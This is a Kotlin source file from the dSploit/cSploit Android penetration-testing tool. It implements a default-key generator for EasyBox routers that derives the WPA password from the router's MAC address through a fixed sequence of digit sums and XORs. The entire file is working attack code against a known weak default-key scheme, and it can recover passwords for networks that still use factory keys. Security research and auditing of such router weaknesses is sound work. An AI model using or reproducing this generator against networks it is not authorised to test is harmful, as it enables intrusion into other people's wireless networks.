/*
 * This file is part of the dSploit.
 *
 * Copyleft of Simone Margaritelli aka evilsocket <evilsocket@gmail.com>
 *
 * dSploit is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * dSploit is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with dSploit.  If not, see <http://www.gnu.org/licenses/>.
 */
package org.csploit.android.wifi.algorithms

import org.csploit.android.wifi.Keygen
import java.util.Locale

class EasyBoxKeygen(ssid: String, mac: String, level: Int, enc: String) :
    Keygen(ssid, mac, level, enc) {

    override fun getKeys(): MutableList<String>? {
        val mac: String = getMacAddress()
        if (mac.length != 12) {
            setErrorMessage("The MAC address is invalid.")
            return null
        }
        var C1: String = Integer.toString(Integer.parseInt(mac.substring(8), 16))

        while (C1.length < 5)
            C1 = "0" + C1

        val S7: Char = C1[1]
        val S8: Char = C1[2]
        val S9: Char = C1[3]
        val S10: Char = C1[4]
        val M9: Char = mac[8]
        val M10: Char = mac[9]
        val M11: Char = mac[10]
        val M12: Char = mac[11]

        val tmpK1: String = Integer.toHexString(
            Character.digit(S7, 16) + Character.digit(S8, 16) +
                Character.digit(M11, 16) + Character.digit(M12, 16)
        )
        val tmpK2: String = Integer.toHexString(
            Character.digit(M9, 16) + Character.digit(M10, 16) +
                Character.digit(S9, 16) + Character.digit(S10, 16)
        )

        val K1: Char = tmpK1[tmpK1.length - 1]
        val K2: Char = tmpK2[tmpK2.length - 1]

        val X1: String = Integer.toHexString(Character.digit(K1, 16) xor Character.digit(S10, 16))
        val X2: String = Integer.toHexString(Character.digit(K1, 16) xor Character.digit(S9, 16))
        val X3: String = Integer.toHexString(Character.digit(K1, 16) xor Character.digit(S8, 16))
        val Y1: String = Integer.toHexString(Character.digit(K2, 16) xor Character.digit(M10, 16))
        val Y2: String = Integer.toHexString(Character.digit(K2, 16) xor Character.digit(M11, 16))
        val Y3: String = Integer.toHexString(Character.digit(K2, 16) xor Character.digit(M12, 16))
        val Z1: String = Integer.toHexString(Character.digit(M11, 16) xor Character.digit(S10, 16))
        val Z2: String = Integer.toHexString(Character.digit(M12, 16) xor Character.digit(S9, 16))
        val Z3: String = Integer.toHexString(Character.digit(K1, 16) xor Character.digit(K2, 16))

        val wpaKey: String = X1 + Y1 + Z1 + X2 + Y2 + Z2 + X3 + Y3 + Z3
        addPassword(wpaKey.uppercase(Locale.getDefault()))
        return getResults()
    }
}
